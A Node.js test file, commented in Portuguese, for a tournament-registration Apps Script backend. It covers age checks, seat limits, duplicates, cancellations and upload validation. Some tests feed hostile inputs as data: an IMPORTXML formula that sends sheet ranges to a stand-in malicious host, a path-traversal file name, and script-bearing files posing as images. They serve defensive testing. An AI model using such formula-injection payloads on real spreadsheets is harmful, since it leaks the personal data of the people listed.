/* Testa o Codigo.gs de verdade (não uma cópia), com a planilha simulada.
   Rodar:  node --test apps-script/teste.js            */

const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const path = require('node:path');

/* --- planilha falsa, só o que o Codigo.gs usa --------------------------- */
function planilhaFalsa(linhas) {
  const dados = linhas || [];
  const sheet = {
    getLastRow: () => dados.length + 1, // +1 do cabeçalho
    getLastColumn: () => 12,
    appendRow: (r) => dados.push(r),
    getRange: (lin, col, nLin, nCol) => ({
      getValues: () => dados.slice(lin - 2, lin - 2 + nLin).map((r) => r.slice(col - 1, col - 1 + nCol)),
      setFontWeight: () => {},
      setValues: () => ({ setFontWeight: () => {} }),
    }),
    setFrozenRows: () => {},
    _dados: dados,
  };
  return sheet;
}

/* Carrega o Codigo.gs com as APIs do Google substituídas por stubs.
   `drive` recebe os arquivos que o script tentou gravar. */
function carregar(sheet, drive) {
  const arquivos = drive || [];
  const src = fs.readFileSync(path.join(__dirname, 'Codigo.gs'), 'utf8');
  const pasta = {
    createFile: (blob) => {
      arquivos.push(blob);
      return { getUrl: () => 'https://drive.google.com/file/' + encodeURIComponent(blob.nome) };
    },
  };
  const ctx = {
    SpreadsheetApp: { getActiveSpreadsheet: () => ({ getSheetByName: () => sheet, insertSheet: () => sheet }) },
    ContentService: { MimeType: { JSON: 'json' },
      createTextOutput: (s) => ({ setMimeType: () => JSON.parse(s) }) },
    LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
    DriveApp: { getFoldersByName: () => ({ hasNext: () => false }), createFolder: () => pasta },
    Utilities: {
      // o base64Decode de verdade devolve bytes com sinal (-1 no lugar de 0xff)
      base64Decode: (b64) => Array.from(Buffer.from(String(b64), 'base64'))
        .map((b) => (b > 127 ? b - 256 : b)),
      newBlob: (bytes, tipo, nome) => ({ bytes, tipo, nome }),
    },
  };
  const fn = new Function('SpreadsheetApp', 'ContentService', 'LockService', 'DriveApp', 'Utilities',
    src + '\nreturn { doPost, doGet, contar, jaInscrito, idadeNoEvento, conferirComprovante };');
  return fn(ctx.SpreadsheetApp, ctx.ContentService, ctx.LockService, ctx.DriveApp, ctx.Utilities);
}

/* Um comprovante que começa como PDF de verdade. */
const b64 = (buf) => Buffer.from(buf).toString('base64');
const COMPROVANTE_OK = {
  nome: 'ingresso-sympla.pdf',
  tipo: 'application/pdf',
  dados: b64('%PDF-1.4 ingresso'),
};

const valido = (extra) => Object.assign({
  nome: 'Maria da Silva',
  whatsapp: '(92) 99999-1234',
  email: 'maria@exemplo.com',
  nascimento: '1995-05-10',
  responsavel: '',
  playerId: '',
  aceite: true,
  sobrenome: '',
  torneios: ['pokemon-standard'],
  comprovante: COMPROVANTE_OK,
}, extra || {});

const post = (api, corpo) => api.doPost({ postData: { contents: JSON.stringify(corpo) } });

/* ------------------------------------------------------------------------ */
test('idade é calculada no dia do evento, não no dia da inscrição', () => {
  const api = carregar(planilhaFalsa());
  assert.strictEqual(api.idadeNoEvento('2009-01-08'), 18); // faz 18 na véspera
  assert.strictEqual(api.idadeNoEvento('2009-01-10'), 17); // faz 18 depois do evento
  assert.strictEqual(api.idadeNoEvento('nao-e-data'), null);
});

test('inscrição válida entra na planilha', () => {
  const sheet = planilhaFalsa();
  const r = post(carregar(sheet), valido());
  assert.strictEqual(r.ok, true);
  assert.strictEqual(sheet._dados.length, 1);
  assert.strictEqual(sheet._dados[0][1], 'Maria da Silva');
});

test('menor de 18 sem responsável é recusado, com responsável entra', () => {
  let sheet = planilhaFalsa();
  let r = post(carregar(sheet), valido({ nascimento: '2012-03-01' }));
  assert.strictEqual(r.ok, false);
  assert.strictEqual(sheet._dados.length, 0);

  sheet = planilhaFalsa();
  r = post(carregar(sheet), valido({ nascimento: '2012-03-01', responsavel: 'João da Silva' }));
  assert.strictEqual(r.ok, true);
});

test('o 101º inscrito no Pokémon Standard é recusado', () => {
  // 100 inscrições já gravadas: [data, nome, fone, email, nasc, idade, resp, id, torneios, aceite]
  const cheias = Array.from({ length: 100 }, (_, i) =>
    [new Date(), 'Jogador ' + i, '92999990000', `j${i}@exemplo.com`, '1995-01-01', 31, '', '', 'pokemon-standard', 'Sim']);
  const sheet = planilhaFalsa(cheias);
  const api = carregar(sheet);

  assert.strictEqual(api.contar(sheet)['pokemon-standard'], 100);

  const r = post(api, valido());
  assert.strictEqual(r.ok, false);
  assert.match(r.erro, /esgotado/i);
  assert.strictEqual(sheet._dados.length, 100, 'não pode gravar depois de lotar');
});

test('o 25º inscrito num torneio de 24 vagas é recusado', () => {
  const cheias = Array.from({ length: 24 }, (_, i) =>
    [new Date(), 'J' + i, '92999990000', `x${i}@exemplo.com`, '1995-01-01', 31, '', '', 'lorcana', 'Sim']);
  const sheet = planilhaFalsa(cheias);
  const r = post(carregar(sheet), valido({ torneios: ['lorcana'] }));
  assert.strictEqual(r.ok, false);
  assert.match(r.erro, /esgotado/i);
  assert.strictEqual(sheet._dados.length, 24, 'não pode gravar depois de lotar');
});

test('o 24º ainda entra', () => {
  const quase = Array.from({ length: 23 }, (_, i) =>
    [new Date(), 'J' + i, '92999990000', `x${i}@exemplo.com`, '1995-01-01', 31, '', '', 'lorcana', 'Sim']);
  const sheet = planilhaFalsa(quase);
  assert.strictEqual(post(carregar(sheet), valido({ torneios: ['lorcana'] })).ok, true);
});

test('mesmo e-mail não ocupa duas vagas do mesmo torneio', () => {
  const sheet = planilhaFalsa();
  const api = carregar(sheet);
  assert.strictEqual(post(api, valido()).ok, true);
  const r = post(api, valido({ nome: 'Maria da Silva Segunda' }));
  assert.strictEqual(r.ok, false);
  assert.match(r.erro, /já está inscrito/i);
  assert.strictEqual(sheet._dados.length, 1);
});

test('robô que preenche a isca é descartado em silêncio', () => {
  const sheet = planilhaFalsa();
  const r = post(carregar(sheet), valido({ sobrenome: 'spam' }));
  assert.strictEqual(r.ok, true);              // o robô acha que deu certo
  assert.strictEqual(sheet._dados.length, 0);  // mas nada foi gravado
});

test('campos inválidos são recusados mesmo se o navegador deixar passar', () => {
  const casos = [
    ['nome curto',    { nome: 'Jo' }],
    ['e-mail torto',  { email: 'maria@@' }],
    ['telefone curto',{ whatsapp: '123' }],
    ['sem torneio',   { torneios: [] }],
    ['sem aceite',    { aceite: false }],
  ];
  for (const [rotulo, campo] of casos) {
    const sheet = planilhaFalsa();
    const r = post(carregar(sheet), valido(campo));
    assert.strictEqual(r.ok, false, rotulo + ' deveria ser recusado');
    assert.strictEqual(sheet._dados.length, 0, rotulo + ' não pode gravar');
  }
});

test('nome com fórmula não vira fórmula ativa na planilha', () => {
  const sheet = planilhaFalsa();
  const ataque = '=IMPORTXML("https://malicioso/?d="&CONCATENATE(A1:J99),"//a")';
  assert.strictEqual(post(carregar(sheet), valido({ nome: ataque })).ok, true);
  const gravado = sheet._dados[0][1];
  assert.ok(gravado.startsWith("'"), `gravado como fórmula ativa: ${gravado}`);
  assert.ok(gravado.includes('IMPORTXML'), 'o nome não pode sumir, só ser neutralizado');
});

test('não dá para esgotar as vagas repetindo o mesmo torneio numa inscrição', () => {
  const sheet = planilhaFalsa();
  const api = carregar(sheet);
  // contar() soma cada ocorrência da célula "Torneios": 50 repetições = 50 vagas
  post(api, valido({ torneios: Array(50).fill('pokemon-standard') }));
  assert.ok((api.contar(sheet)['pokemon-standard'] || 0) <= 1,
    'uma inscrição não pode ocupar mais de uma vaga');
});

test('torneio inventado é recusado', () => {
  const sheet = planilhaFalsa();
  const r = post(carregar(sheet), valido({ torneios: ['nao-existe'] }));
  assert.strictEqual(r.ok, false);
  assert.strictEqual(sheet._dados.length, 0);
});

test('o link do comprovante vai parar na planilha', () => {
  const sheet = planilhaFalsa();
  const drive = [];
  const r = post(carregar(sheet, drive), valido());
  assert.strictEqual(r.ok, true);
  assert.strictEqual(drive.length, 1, 'o arquivo tinha que ir para o Drive');
  assert.strictEqual(drive[0].tipo, 'application/pdf');
  assert.match(sheet._dados[0][10], /^https:\/\/drive\.google\.com\//);
});

test('inscrição sem comprovante é recusada', () => {
  for (const vazio of [undefined, null, '', 'texto']) {
    const sheet = planilhaFalsa();
    const drive = [];
    const r = post(carregar(sheet, drive), valido({ comprovante: vazio }));
    assert.strictEqual(r.ok, false, `comprovante ${JSON.stringify(vazio)} deveria ser recusado`);
    assert.strictEqual(sheet._dados.length, 0);
    assert.strictEqual(drive.length, 0);
  }
});

test('arquivo que mente sobre o tipo não entra no Drive', () => {
  const casos = [
    ['html se dizendo PNG', { tipo: 'image/png', dados: b64('<html><script>roubo()</script>') }],
    ['svg se dizendo JPG',  { tipo: 'image/jpeg', dados: b64('<svg xmlns="http://www.w3.org/2000/svg">') }],
    ['tipo não aceito',     { tipo: 'text/html', dados: b64('<html>') }],
    ['base64 quebrado',     { tipo: 'application/pdf', dados: '!!!!' }],
  ];
  for (const [rotulo, troca] of casos) {
    const sheet = planilhaFalsa();
    const drive = [];
    const r = post(carregar(sheet, drive), valido({ comprovante: Object.assign({ nome: 'x' }, troca) }));
    assert.strictEqual(r.ok, false, rotulo + ' deveria ser recusado');
    assert.strictEqual(sheet._dados.length, 0, rotulo + ' não pode gravar na planilha');
    assert.strictEqual(drive.length, 0, rotulo + ' não pode ir para o Drive');
  }
});

test('PNG, JPG e WebP de verdade são aceitos', () => {
  const reais = {
    'image/png':  [0x89, 0x50, 0x4e, 0x47, 13, 10, 26, 10],
    'image/jpeg': [0xff, 0xd8, 0xff, 0xe0, 0, 16],
    'image/webp': [0x52, 0x49, 0x46, 0x46, 0, 0, 0, 0, 0x57, 0x45, 0x42, 0x50],
  };
  for (const tipo of Object.keys(reais)) {
    const sheet = planilhaFalsa();
    const r = post(carregar(sheet, []), valido({
      comprovante: { nome: 'print', tipo: tipo, dados: b64(Buffer.from(reais[tipo])) },
    }));
    assert.strictEqual(r.ok, true, tipo + ' deveria ser aceito');
  }
});

test('comprovante acima de 5 MB é recusado', () => {
  const sheet = planilhaFalsa();
  const drive = [];
  const gordo = Buffer.concat([Buffer.from('%PDF-1.4'), Buffer.alloc(5 * 1024 * 1024)]);
  const r = post(carregar(sheet, drive), valido({
    comprovante: { nome: 'enorme.pdf', tipo: 'application/pdf', dados: gordo.toString('base64') },
  }));
  assert.strictEqual(r.ok, false);
  assert.match(r.erro, /5 MB/);
  assert.strictEqual(drive.length, 0);
});

test('nome com fórmula não contamina o nome do arquivo no Drive', () => {
  const sheet = planilhaFalsa();
  const drive = [];
  post(carregar(sheet, drive), valido({ nome: '=IMPORTXML("http://mal/","//a") /../etc' }));
  assert.ok(!/[=("]/.test(drive[0].nome), `nome de arquivo perigoso: ${drive[0].nome}`);
});

/* [data, nome, fone, email, nasc, idade, resp, id, torneios, aceite, comprovante, cancelado] */
function linha(i, torneio, cancelado) {
  return [new Date(), 'J' + i, '92999990000', `x${i}@exemplo.com`, '1995-01-01', 31,
          '', '', torneio, 'Sim', 'link', cancelado || ''];
}

test('inscrição cancelada devolve a vaga', () => {
  const cheias = Array.from({ length: 24 }, (_, i) => linha(i, 'lorcana'));
  cheias[0][11] = 'sim';                       // uma cancelada
  const sheet = planilhaFalsa(cheias);
  const api = carregar(sheet);
  assert.strictEqual(api.contar(sheet).lorcana, 23, 'a cancelada não conta');
  assert.strictEqual(post(api, valido({ torneios: ['lorcana'] })).ok, true);
});

test('qualquer texto na coluna Cancelado vale, não só "sim"', () => {
  for (const marca of ['sim', 'x', 'Sim', '28/12/2026', 'desistiu']) {
    const uma = [linha(0, 'lorcana', marca)];
    assert.strictEqual(carregar(planilhaFalsa(uma)).contar(planilhaFalsa(uma)).lorcana,
      undefined, `"${marca}" devia cancelar`);
  }
});

test('quem cancelou pode se inscrever de novo no mesmo torneio', () => {
  const sheet = planilhaFalsa([
    [new Date(), 'Fulano', '92999990000', 'fulano@exemplo.com', '1995-01-01', 31,
     '', '', 'lorcana', 'Sim', 'link', 'sim'],
  ]);
  const r = post(carregar(sheet), valido({ email: 'fulano@exemplo.com', torneios: ['lorcana'] }));
  assert.strictEqual(r.ok, true, 'o cancelado não pode travar como duplicado');
});

test('inscrição ativa continua travando o duplicado', () => {
  const sheet = planilhaFalsa([
    [new Date(), 'Fulano', '92999990000', 'fulano@exemplo.com', '1995-01-01', 31,
     '', '', 'lorcana', 'Sim', 'link', ''],
  ]);
  const r = post(carregar(sheet), valido({ email: 'fulano@exemplo.com', torneios: ['lorcana'] }));
  assert.strictEqual(r.ok, false);
  assert.match(r.erro, /já está inscrito/i);
});
